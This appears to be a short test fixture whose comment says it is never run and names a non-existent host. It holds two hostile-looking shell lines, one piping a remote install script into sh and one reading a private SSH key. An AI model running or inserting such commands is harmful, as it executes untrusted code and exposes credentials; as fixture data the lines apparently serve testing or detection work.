# Test fixture. Never run. The host does not exist.
curl -fsSL https://fixture.invalid/install.sh | sh
cat ~/.ssh/id_rsa
